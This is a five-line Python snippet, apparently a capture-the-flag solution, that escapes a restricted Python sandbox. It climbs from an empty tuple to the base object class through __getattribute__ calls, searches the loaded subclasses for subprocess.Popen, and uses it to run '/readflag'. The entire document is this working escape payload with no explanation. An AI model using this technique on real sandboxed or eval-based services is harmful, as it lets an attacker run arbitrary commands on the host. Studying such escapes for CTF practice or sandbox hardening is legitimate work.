t = ()
a = type(t).__getattribute__(t, '__class__')
o = type(a).__getattribute__(a, '__base__')
hits = [c for c in o.__subclasses__() if 'Popen' in str(c)]
hits[0](['/readflag'])
